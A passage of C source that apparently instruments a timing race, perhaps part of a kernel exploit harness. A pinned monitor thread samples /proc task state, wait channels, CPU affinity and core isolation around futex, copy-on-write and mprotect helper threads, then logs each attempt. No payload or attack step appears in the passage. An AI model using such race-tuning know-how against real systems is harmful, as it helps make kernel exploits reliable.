  for (unsigned int i = 0; i < monitor->active_wchan_count; i++) {
    const struct readiness_active_wchan_event *entry =
        &monitor->active_wchan_trace[i];
    pr_info("COWWCHAN attempt=%d target=waiter tid=%d poll=%llu "
            "state=%d/%d gate=%d/%d runnable=%d/%d pselect_active=%d/%d "
            "start_us=%lld end_us=%lld elapsed_us=%lld observer_cpu=%d "
            "wchan_errno=%d wchan=%s\n",
            route_attempt, entry->tid, entry->polls,
            entry->state_before, entry->state_after,
            entry->gate_before, entry->gate_after,
            entry->runnable_before, entry->runnable_after,
            entry->pselect_before, entry->pselect_after,
            entry->start_us, entry->end_us,
            entry->end_us - entry->start_us, entry->observer_cpu,
            entry->wchan_errno,
            entry->wchan[0] ? entry->wchan : "unavailable");
  }
}
#endif
#endif

#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
static void readiness_consumer_format_cpu_list(unsigned long long mask,
                                               char *buf, size_t buf_size) {
  if (!buf || buf_size == 0)
    return;
  buf[0] = '\0';
  if (mask == 0) {
    snprintf(buf, buf_size, "none");
    return;
  }
  size_t used = 0;
  int first = 1;
  for (int cpu = 0; cpu < 64;) {
    if ((mask & (1ULL << cpu)) == 0) {
      cpu++;
      continue;
    }
    int start = cpu;
    int end = cpu;
    while (end < 63 && (mask & (1ULL << (end + 1))) != 0)
      end++;
    int written = snprintf(buf + used, buf_size - used, "%s%d",
                          first ? "" : ",", start);
    if (written < 0 || (size_t)written >= buf_size - used) {
      buf[buf_size - 1] = '\0';
      return;
    }
    used += (size_t)written;
    if (end > start) {
      written = snprintf(buf + used, buf_size - used, "-%d", end);
      if (written < 0 || (size_t)written >= buf_size - used) {
        buf[buf_size - 1] = '\0';
        return;
      }
      used += (size_t)written;
    }
    first = 0;
    cpu = end + 1;
  }
}

static void readiness_consumer_state_flush(
    const struct readiness_block_monitor *monitor, int route_attempt) {
  int count = atomic_load_explicit(&monitor->consumer_trace_count,
                                   memory_order_acquire);
  int truncated = count > READINESS_CONSUMER_STATE_TRACE_CAP;
  if (truncated)
    count = READINESS_CONSUMER_STATE_TRACE_CAP;
  pr_info("COWCONSUMER attempt=%d tid=%d open_errno=%d events=%d "
          "capacity=%d truncated=%d\n",
          route_attempt, monitor->consumer_tid,
          monitor->consumer_stat_open_errno, count,
          READINESS_CONSUMER_STATE_TRACE_CAP, truncated);
  for (int i = 0; i < count; i++) {
    const struct readiness_consumer_state_event *entry =
        &monitor->consumer_trace[i];
    char allowed_cpu_list[192];
    if (entry->affinity_ret == 0)
      readiness_consumer_format_cpu_list(entry->allowed_mask,
                                         allowed_cpu_list,
                                         sizeof(allowed_cpu_list));
    else
      snprintf(allowed_cpu_list, sizeof(allowed_cpu_list), "unavailable");
    pr_info("COWCONSUMER attempt=%d tid=%d state=%d/%c state_errno=%d "
            "last_cpu=%d poll=%llu at_us=%lld elapsed_us=%lld "
            "affinity_ret=%d affinity_errno=%d allowed_mask=%016llx "
            "allowed_cpu_list=%s gate=%d/%d runnable=%d/%d "
            "pselect_active=%d/%d observer_cpu=%d "
            "core_ctl_sample_poll=%llu core_ctl_at_us=%lld "
            "online_mask=%016llx isolated_mask=%016llx "
            "available_mask=%016llx core_ctl_errno=%d\n",
            route_attempt, entry->tid, entry->state,
            entry->state ? (char)entry->state : '?', entry->state_errno,
            entry->last_cpu, entry->polls, entry->at_us, entry->elapsed_us,
            entry->affinity_ret, entry->affinity_errno,
            entry->allowed_mask, allowed_cpu_list, entry->gate_before,
            entry->gate_after, entry->runnable_before, entry->runnable_after,
            entry->pselect_before, entry->pselect_after, entry->observer_cpu,
            entry->core_ctl_sample_poll, entry->core_ctl_at_us,
            entry->core_ctl_online_mask, entry->core_ctl_isolated_mask,
            entry->core_ctl_available_mask, entry->core_ctl_errno);
  }
}
#endif

#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
static int readiness_capture_task_wchan(pid_t tid, char *buf,
                                        size_t buf_size) {
  if (!buf || buf_size < 2)
    return EINVAL;
  buf[0] = '\0';
  char path[64];
  snprintf(path, sizeof(path), "/proc/self/task/%d/wchan", tid);
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0)
    return errno;
  ssize_t len = read(fd, buf, buf_size - 1);
  int read_errno = len < 0 ? errno : 0;
  close(fd);
  if (len < 0)
    return read_errno;
  buf[len] = '\0';
  for (ssize_t i = 0; i < len; i++) {
    if (buf[i] == '\n' || buf[i] == '\r') {
      buf[i] = '\0';
      break;
    }
  }
  return 0;
}

static void readiness_record_block_sample(
    struct readiness_block_monitor *monitor, char task_state,
    unsigned long long polls, int gate, int runnable_after_gate,
    int pselect_active, int task_stat_fd) {
  monitor->block_seen = 1;
  monitor->block_state = (int)(unsigned char)task_state;
  monitor->block_gate = gate;
  monitor->block_runnable_after_gate = runnable_after_gate;
  monitor->block_pselect_started =
      atomic_load_explicit(&monitor->pselect_call_started,
                           memory_order_acquire);
  monitor->block_pselect_active_at_state = pselect_active;
  monitor->block_polls = polls;
  monitor->block_at_us = readiness_now_us();
  /* Preserve the state sample before doing any optional procfs work. The
   * wchan read can outlast the pselect window and must not classify this
   * sample or delay the monitor's active-window check. */
  monitor->block_pselect_active_after_state = atomic_load_explicit(
      &monitor->pselect_active, memory_order_acquire);
  monitor->block_pselect_active_after_wchan = -1;
  monitor->block_wchan_errno = -1;
  monitor->block_wchan_state_after = -1;
  monitor->block_wchan_elapsed_us = -1;
  monitor->block_wchan[0] = '\0';
  long long wchan_start_us = readiness_now_us();
  monitor->block_wchan_errno = readiness_capture_task_wchan(
      monitor->tid, monitor->block_wchan, sizeof(monitor->block_wchan));
  monitor->block_wchan_state_after = (int)(unsigned char)
      readiness_task_state(task_stat_fd);
  monitor->block_pselect_active_after_wchan = atomic_load_explicit(
      &monitor->pselect_active, memory_order_acquire);
  monitor->block_wchan_elapsed_us = readiness_now_us() - wchan_start_us;
}

static void readiness_log_block_wchan_snapshot(
    struct readiness_block_monitor *monitor) {
  if (!monitor->block_seen)
    return;
  pr_info("readiness monitor block snapshot tid=%d "
          "state_before_wchan=%d state_after_wchan=%d polls=%llu "
          "at_us=%lld gate=%d runnable_after_gate=%d runnable_poll=%llu "
          "pselect_started=%d pselect_active_state=%d/%d "
          "wchan_capture=live-first-D wchan_elapsed_us=%lld "
          "pselect_active_after_wchan=%d "
          "wchan_errno=%d wchan=%s\n",
          monitor->tid, monitor->block_state,
          monitor->block_wchan_state_after, monitor->block_polls,
          monitor->block_at_us,
          monitor->block_gate, monitor->block_runnable_after_gate,
          monitor->runnable_after_gate_polls,
          monitor->block_pselect_started,
          monitor->block_pselect_active_at_state,
          monitor->block_pselect_active_after_state,
          monitor->block_wchan_elapsed_us,
          monitor->block_pselect_active_after_wchan,
          monitor->block_wchan_errno,
          monitor->block_wchan[0] ? monitor->block_wchan : "unavailable");
}

static void readiness_record_locker_block_sample(
    struct readiness_block_monitor *monitor, char task_state,
    unsigned long long polls, int gate, int pselect_active) {
  if (monitor->locker_block_seen)
    return;
  monitor->locker_block_seen = 1;
  monitor->locker_block_state = (int)(unsigned char)task_state;
  monitor->locker_block_gate = gate;
  monitor->locker_block_pselect_active = pselect_active;
  monitor->locker_block_polls = polls;
  monitor->locker_block_at_us = readiness_now_us();
  monitor->locker_block_wchan_errno = -1;
  monitor->locker_block_wchan[0] = '\0';
  /* Read the wait channel while this TID is still present and in D state.
   * Keep the result in memory so logging cannot extend the observed window. */
  monitor->locker_block_wchan_errno = readiness_capture_task_wchan(
      atomic_load_explicit(&monitor->locker_tid, memory_order_acquire),
      monitor->locker_block_wchan, sizeof(monitor->locker_block_wchan));
}

static void readiness_log_locker_block_wchan_snapshot(
    struct readiness_block_monitor *monitor) {
  if (!monitor->locker_block_seen)
    return;
  pr_info("readiness monitor mprotect-helper block snapshot tid=%d "
          "state=%d polls=%llu at_us=%lld gate=%d pselect_active=%d "
          "wchan_capture=live-first-D "
          "wchan_errno=%d wchan=%s\n",
          atomic_load_explicit(&monitor->locker_tid, memory_order_acquire),
          monitor->locker_block_state, monitor->locker_block_polls,
          monitor->locker_block_at_us, monitor->locker_block_gate,
          monitor->locker_block_pselect_active,
          monitor->locker_block_wchan_errno,
          monitor->locker_block_wchan[0] ? monitor->locker_block_wchan
                                         : "unavailable");
}

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
static void readiness_checkpoint_locker_block_sample(
    const struct readiness_block_monitor *monitor) {
  char detail[256];
  snprintf(detail, sizeof(detail),
           "state=%d,at_us=%lld,gate=%d,pselect_active=%d,"
           "wchan_capture=live-first-D,wchan_errno=%d,wchan=%s",
           monitor->locker_block_state, monitor->locker_block_at_us,
           monitor->locker_block_gate, monitor->locker_block_pselect_active,
           monitor->locker_block_wchan_errno,
           monitor->locker_block_wchan[0] ? monitor->locker_block_wchan
                                          : "unavailable");
  if (monitor->locker_block_seen)
    rmg_diag_checkpoint_text("readiness-monitor-locker-block",
                             atomic_load_explicit(&monitor->locker_tid,
                                                  memory_order_acquire),
                             monitor->locker_block_polls, detail);
  snprintf(detail, sizeof(detail),
           "open_errno=%d,polls=%llu,blocked_samples=%llu,first_state=%d,last_state=%d",
           monitor->locker_open_errno, monitor->locker_polls,
           monitor->locker_blocked_samples, monitor->locker_first_state,
           monitor->locker_last_state);
  rmg_diag_checkpoint_text("readiness-monitor-locker-summary",
                           atomic_load_explicit(&monitor->locker_tid,
                                                memory_order_acquire),
                           monitor->locker_polls, detail);
}
#endif

static void readiness_log_locker_monitor_summary(
    const struct readiness_block_monitor *monitor) {
  pr_info("readiness mprotect-helper monitor tid=%d open_errno=%d "
          "polls=%llu blocked_samples=%llu first_state=%d last_state=%d "
          "block_seen=%d block_state=%d block_at_us=%lld "
          "wchan_errno=%d wchan=%s\n",
          atomic_load_explicit(&monitor->locker_tid, memory_order_acquire),
          monitor->locker_open_errno, monitor->locker_polls,
          monitor->locker_blocked_samples, monitor->locker_first_state,
          monitor->locker_last_state, monitor->locker_block_seen,
          monitor->locker_block_state, monitor->locker_block_at_us,
          monitor->locker_block_wchan_errno,
          monitor->locker_block_wchan[0] ? monitor->locker_block_wchan
                                         : "unavailable");
}

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
static void readiness_checkpoint_block_sample(
    const struct readiness_block_monitor *monitor) {
  if (!monitor->block_seen)
    return;
  const char *stage = !monitor->block_gate
                          ? "readiness-monitor-pre-gate-block"
                          : ((!monitor->block_pselect_active_at_state ||
                              !monitor->block_pselect_active_after_state)
                                 ? "readiness-monitor-block-state-outside-pselect"
                                 : (!monitor->block_runnable_after_gate
                                        ? "readiness-monitor-block-state-before-runnable"
                                        : "readiness-monitor-block-state-during-pselect"));
  char detail[384];
  snprintf(detail, sizeof(detail),
           "state_before_wchan=%d,state_after_wchan=%d,gate=%d,"
           "runnable_after_gate=%d,runnable_poll=%llu,"
           "pselect_started=%d,pselect_active_at_state=%d,"
           "pselect_active_after_state=%d,wchan_capture=live-first-D,"
           "wchan_elapsed_us=%lld,pselect_active_after_wchan=%d,"
           "wchan_errno=%d,wchan=%s,"
           "first_state=%d",
           monitor->block_state, monitor->block_wchan_state_after,
           monitor->block_gate,
           monitor->block_runnable_after_gate,
           monitor->runnable_after_gate_polls,
           monitor->block_pselect_started,
           monitor->block_pselect_active_at_state,
           monitor->block_pselect_active_after_state,
           monitor->block_wchan_elapsed_us,
           monitor->block_pselect_active_after_wchan,
           monitor->block_wchan_errno,
           monitor->block_wchan[0] ? monitor->block_wchan : "unavailable",
           monitor->first_state);
  rmg_diag_checkpoint_text(stage, monitor->tid, monitor->block_polls,
                           detail);
}
#endif
#else
static void readiness_log_task_wchan(pid_t tid) {
  char path[64];
  char buf[128];
  snprintf(path, sizeof(path), "/proc/self/task/%d/wchan", tid);
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    pr_info("readiness monitor wchan tid=%d monitor_tid=%ld open_errno=%d\n",
            tid, syscall(SYS_gettid), errno);
    return;
  }
  ssize_t len = read(fd, buf, sizeof(buf) - 1);
  int read_errno = errno;
  close(fd);
  if (len < 0) {
    pr_info("readiness monitor wchan tid=%d monitor_tid=%ld read_errno=%d\n",
            tid, syscall(SYS_gettid), read_errno);
    return;
  }
  buf[len] = '\0';
  for (ssize_t i = 0; i < len; i++) {
    if (buf[i] == '\n' || buf[i] == '\r') {
      buf[i] = '\0';
      break;
    }
  }
  pr_info("readiness monitor wchan tid=%d monitor_tid=%ld value=%s\n",
          tid, syscall(SYS_gettid), buf);
}
#endif

static void *readiness_block_monitor_thread(void *arg) {
  struct readiness_block_monitor *monitor = arg;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-monitor-thread-entry",
                                      syscall(SYS_gettid), monitor->tid);
#endif
  disable_rseq_for_thread();
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-monitor-rseq-done",
                                      syscall(SYS_gettid), monitor->seq);
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
  int waiter_schedstat_fd = -1;
#if defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE)
  int helper_schedstat_fd = -1;
#endif
#endif

#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
  int waiter_core = atomic_load_explicit(&route_waiter_core,
                                         memory_order_acquire);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-monitor-affinity-start",
                                      waiter_core, monitor->tid);
#endif
  if (readiness_pin_passive_observer(
          waiter_core, &monitor->observer_core, &monitor->helper_core,
          &monitor->observer_inherited_affinity,
          &monitor->observer_allowed_affinity,
          &monitor->observer_effective_affinity) != 0) {
    monitor->observer_affinity_errno = errno ? errno : EINVAL;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    readiness_checkpoint_preserve_errno("readiness-monitor-affinity-failed",
                                        waiter_core,
                                        monitor->observer_affinity_errno);
#endif
    /* This is a recoverable observer setup failure. pr_error() calls exit()
     * and would terminate the owner thread while it may be in FUTEX_LOCK_PI. */
    pr_warning("readiness passive monitor affinity failed waiter_core=%d "
               "errno=%d\n",
               waiter_core, monitor->observer_affinity_errno);
    atomic_store_explicit(&monitor->ready, 1, memory_order_release);
    return NULL;
  }
  pr_info("readiness passive monitor affinity inherited=%016llx "
          "allowed=%016llx helper_core=%d effective=%016llx "
          "observer_core=%d sched_cpu=%d waiter_core=%d\n",
          monitor->observer_inherited_affinity,
          monitor->observer_allowed_affinity, monitor->helper_core,
          monitor->observer_effective_affinity, monitor->observer_core,
          sched_getcpu(), waiter_core);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-monitor-affinity-ready",
                                      monitor->observer_core,
                                      monitor->observer_effective_affinity);
#endif
#endif

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-monitor-thread-start", monitor->tid,
                      monitor->seq);
#endif
  int fd = readiness_open_task_stat(monitor->tid);
  if (fd < 0) {
    monitor->open_errno = errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-monitor-open-failed", monitor->tid,
                        monitor->open_errno);
#endif
    atomic_store_explicit(&monitor->ready, 1, memory_order_release);
    return NULL;
  }
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
  monitor->active_wchan_fd = readiness_open_task_wchan(monitor->tid);
  monitor->active_wchan_open_errno = monitor->active_wchan_fd >= 0
      ? 0 : errno;
  pr_info("readiness active-wchan monitor tid=%d open_errno=%d\n",
          monitor->tid, monitor->active_wchan_open_errno);
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
  waiter_schedstat_fd = readiness_open_task_schedstat(monitor->tid);
  if (waiter_schedstat_fd < 0)
    monitor->waiter_schedstat.open_errno = errno;
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-monitor-open", monitor->tid, fd);
  readiness_checkpoint_preserve_errno("readiness-monitor-ready-publish",
                                      monitor->tid, fd);
#endif
  atomic_store_explicit(&monitor->ready, 1, memory_order_release);

#if defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE)
  while (!atomic_load_explicit(&monitor->helper_stat_ready,
                               memory_order_acquire) &&
         !atomic_load_explicit(&monitor->stop, memory_order_acquire))
    __asm__ volatile("yield" ::: "memory");
  if (atomic_load_explicit(&monitor->stop, memory_order_acquire)) {
    close(fd);
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
    if (monitor->active_wchan_fd >= 0)
      close(monitor->active_wchan_fd);
    monitor->active_wchan_fd = -1;
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
    if (waiter_schedstat_fd >= 0)
      close(waiter_schedstat_fd);
#endif
    return NULL;
  }
  int helper_fd = monitor->helper_stat_fd;
#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
  char helper_wchan_path[64];
  snprintf(helper_wchan_path, sizeof(helper_wchan_path),
           "/proc/self/task/%d/wchan", monitor->helper_tid);
  monitor->helper_wchan_fd = open(helper_wchan_path, O_RDONLY | O_CLOEXEC);
  monitor->helper_wchan_open_errno =
      monitor->helper_wchan_fd < 0 ? errno : 0;
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
  helper_schedstat_fd = readiness_open_task_schedstat(monitor->helper_tid);
  if (helper_schedstat_fd < 0)
    monitor->helper_schedstat.open_errno = errno;
#endif
#endif

#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
  while (!atomic_load_explicit(&monitor->locker_stat_ready,
                               memory_order_acquire) &&
         !atomic_load_explicit(&monitor->stop, memory_order_acquire))
    __asm__ volatile("yield" ::: "memory");
  if (atomic_load_explicit(&monitor->stop, memory_order_acquire)) {
    close(fd);
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
    if (monitor->active_wchan_fd >= 0)
      close(monitor->active_wchan_fd);
    monitor->active_wchan_fd = -1;
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
    if (waiter_schedstat_fd >= 0)
      close(waiter_schedstat_fd);
    if (helper_schedstat_fd >= 0)
      close(helper_schedstat_fd);
#endif
    return NULL;
  }
  int locker_fd = monitor->locker_stat_fd;
#endif

#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
  int core_ctl_fd = open(READINESS_CORE_CTL_PATH, O_RDONLY | O_CLOEXEC);
  int core_ctl_errno = core_ctl_fd < 0 ? errno : 0;
  unsigned long long core_ctl_sample_poll = 0;
  long long core_ctl_at_us = 0;
  unsigned long long core_ctl_online_mask = 0;
  unsigned long long core_ctl_isolated_mask = 0;
#if defined(RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY) && \
    RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY
  {
    int saved_errno = errno;
    core_ctl_errno = readiness_core_ctl_masks(
        core_ctl_fd, &core_ctl_online_mask, &core_ctl_isolated_mask);
    core_ctl_at_us = readiness_now_us();
#if defined(RMG_DIAG_COW_ISOLATE_TRACE) && RMG_DIAG_COW_ISOLATE_TRACE
    readiness_log_cpu_isolation(0, core_ctl_sample_poll, core_ctl_at_us);
#endif
    errno = saved_errno;
  }
#endif
#endif
#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
  int consumer_saved_errno = errno;
  monitor->consumer_stat_fd = monitor->consumer_tid > 0
      ? readiness_open_task_stat((pid_t)monitor->consumer_tid) : -1;
  monitor->consumer_stat_open_errno = monitor->consumer_stat_fd >= 0
      ? 0 : (monitor->consumer_tid > 0 ? errno : ESRCH);
  errno = consumer_saved_errno;
  pr_info("readiness consumer monitor tid=%d open_errno=%d\n",
          monitor->consumer_tid, monitor->consumer_stat_open_errno);
#endif
  unsigned long long polls = 0;
  unsigned long long blocked_samples = 0;
  int first_state = 0;
  int last_state = 0;
  int armed_logged = 0;
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
  int dstate_trace_recorded = 0;
  int dstate_trace_pending = 0;
#endif
#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
  unsigned long long helper_d_streak = 0;
#endif
  while (!atomic_load_explicit(&monitor->stop, memory_order_acquire)) {
    if (!atomic_load_explicit(&monitor->armed, memory_order_acquire)) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }
    if (!armed_logged) {
      armed_logged = 1;
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
      readiness_trace_mark(READINESS_TRACE_MONITOR_ARMED, 0);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-monitor-armed", monitor->tid,
                          monitor->seq);
#endif
    }
#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER_EVERY_POLL) && \
    RMG_DIAG_PASSIVE_COW_OBSERVER_EVERY_POLL
    int passive_sample_due = 1;
#else
    int passive_sample_due = ((polls + 1) % 4) == 0;
#endif
    int passive_gate_before = 0;
    int passive_runnable_before = 0;
    int passive_active_before = 0;
    if (passive_sample_due) {
      passive_gate_before = atomic_load_explicit(&monitor->trigger_gate,
                                                 memory_order_acquire);
      passive_runnable_before = atomic_load_explicit(
          &monitor->runnable_after_gate, memory_order_acquire);
      passive_active_before = atomic_load_explicit(&monitor->pselect_active,
                                                   memory_order_acquire);
    }
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
    int schedstat_active_before = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
#endif
#if defined(RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE) && \
    RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE
    int task_stat_priority = -1;
#endif
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
    int task_last_cpu = -1;
    char task_state = readiness_task_state_cpu(
        fd, &task_last_cpu,
#if defined(RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE) && \
        RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE
        &task_stat_priority
#else
        NULL
#endif
    );
#elif defined(RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE) && \
    RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE
    char task_state =
        readiness_task_state_cpu(fd, NULL, &task_stat_priority);
#else
    char task_state = readiness_task_state(fd);
#endif
#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
    int schedstat_active_after = atomic_load_explicit(
        &monitor->pselect_active, memory_order_acquire);
#endif
    if (atomic_load_explicit(&monitor->stop, memory_order_acquire))
      break;
#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
    long long passive_sample_at_us = passive_sample_due
        ? readiness_now_us() : 0;
    int passive_gate_after = passive_sample_due
        ? atomic_load_explicit(&monitor->trigger_gate, memory_order_acquire)
        : 0;
    int passive_runnable_after = passive_sample_due
        ? atomic_load_explicit(&monitor->runnable_after_gate,
                               memory_order_acquire)
        : 0;
    int passive_active_after = passive_sample_due
        ? atomic_load_explicit(&monitor->pselect_active, memory_order_acquire)
        : 0;
#endif
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
    int active_wchan_sample_due = 1;
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_SPARSE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_SPARSE
    active_wchan_sample_due = monitor->active_wchan_count == 0 ||
        polls == 0 || last_state != (int)(unsigned char)task_state ||
        task_state == 'D';
#endif
    if (passive_gate_before && passive_gate_after &&
        passive_active_before && passive_active_after &&
        active_wchan_sample_due) {
      readiness_active_wchan_capture(
          monitor, fd, task_state, polls + 1, passive_gate_before,
          passive_runnable_before, passive_active_before);
    }
#endif
#if (defined(RMG_DIAG_READINESS_STATE_TRACE) && \
     (!defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) || \
      !RMG_DIAG_COW_PER_SAMPLE_TRACE)) || \
    (defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE)
    int previous_state = last_state;
#endif
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE && \
    ((!defined(RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY) || \
      !RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY) || \
     (defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
      RMG_DIAG_COW_CONSUMER_STATE_TRACE))
    int monitor_state_changed = polls == 0 ||
        last_state != (int)(unsigned char)task_state;
#endif
    polls++;
    last_state = (int)(unsigned char)task_state;
    if (polls == 1)
      first_state = last_state;
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
#if !defined(RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY) || \
    !RMG_DIAG_COW_CORE_CTL_SNAPSHOT_ONLY
    if (polls == 1 || (polls % 4) == 0 || monitor_state_changed ||
        task_state == 'D') {
      int saved_errno = errno;
      core_ctl_errno = readiness_core_ctl_masks(
          core_ctl_fd, &core_ctl_online_mask, &core_ctl_isolated_mask);
      core_ctl_sample_poll = polls;
      core_ctl_at_us = readiness_now_us();
#if defined(RMG_DIAG_COW_ISOLATE_TRACE) && RMG_DIAG_COW_ISOLATE_TRACE
      readiness_log_cpu_isolation(polls, core_ctl_sample_poll,
                                  core_ctl_at_us);
#endif
      errno = saved_errno;
    }
#endif
#endif
#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
    if (polls == 1 || (polls % 4) == 0 || monitor_state_changed ||
        task_state == 'D') {
      struct readiness_consumer_state_event sample = {0};
      int discovered_consumer_tid = rmg_diag_route_consumer_tid();
      if (discovered_consumer_tid > 0 &&
          discovered_consumer_tid != monitor->consumer_tid) {
        if (monitor->consumer_stat_fd >= 0)
          close(monitor->consumer_stat_fd);
        monitor->consumer_tid = discovered_consumer_tid;
        monitor->consumer_stat_fd = -1;
      }
      if (monitor->consumer_tid > 0 && monitor->consumer_stat_fd < 0) {
        int open_saved_errno = errno;
        monitor->consumer_stat_fd = readiness_open_task_stat(
            (pid_t)monitor->consumer_tid);
        monitor->consumer_stat_open_errno = monitor->consumer_stat_fd >= 0
            ? 0 : errno;
        errno = open_saved_errno;
      }
      sample.tid = monitor->consumer_tid;
      sample.polls = polls;
      sample.last_cpu = -1;
      sample.affinity_ret = -1;
      sample.affinity_errno = ESRCH;
      sample.core_ctl_sample_poll = core_ctl_sample_poll;
      sample.core_ctl_at_us = core_ctl_at_us;
      sample.core_ctl_online_mask = core_ctl_online_mask;
      sample.core_ctl_isolated_mask = core_ctl_isolated_mask;
      sample.core_ctl_available_mask =
          core_ctl_online_mask & ~core_ctl_isolated_mask;
      sample.core_ctl_errno = core_ctl_errno;
      sample.gate_before = atomic_load_explicit(&monitor->trigger_gate,
                                                memory_order_acquire);
      sample.runnable_before = atomic_load_explicit(
          &monitor->runnable_after_gate, memory_order_acquire);
      sample.pselect_before = atomic_load_explicit(
          &monitor->pselect_active, memory_order_acquire);
      int sample_saved_errno = errno;
      long long sample_start_us = readiness_now_us();
      errno = 0;
      char consumer_state = readiness_task_state_cpu(
          monitor->consumer_stat_fd, &sample.last_cpu, NULL);
      sample.state = (int)(unsigned char)consumer_state;
      sample.state_errno = consumer_state != 0 ? 0 :
          (errno ? errno : EIO);

      cpu_set_t consumer_allowed;
      CPU_ZERO(&consumer_allowed);
      if (monitor->consumer_tid > 0) {
        errno = 0;
        sample.affinity_ret = sched_getaffinity(
            (pid_t)monitor->consumer_tid, sizeof(consumer_allowed),
            &consumer_allowed);
        sample.affinity_errno = sample.affinity_ret == 0 ? 0 : errno;
        if (sample.affinity_ret == 0) {
          for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
            if (CPU_ISSET(cpu, &consumer_allowed))
              sample.allowed_mask |= 1ULL << cpu;
          }
        }
      }
      sample.observer_cpu = sched_getcpu();
      sample.at_us = readiness_now_us();
      sample.elapsed_us = sample.at_us - sample_start_us;
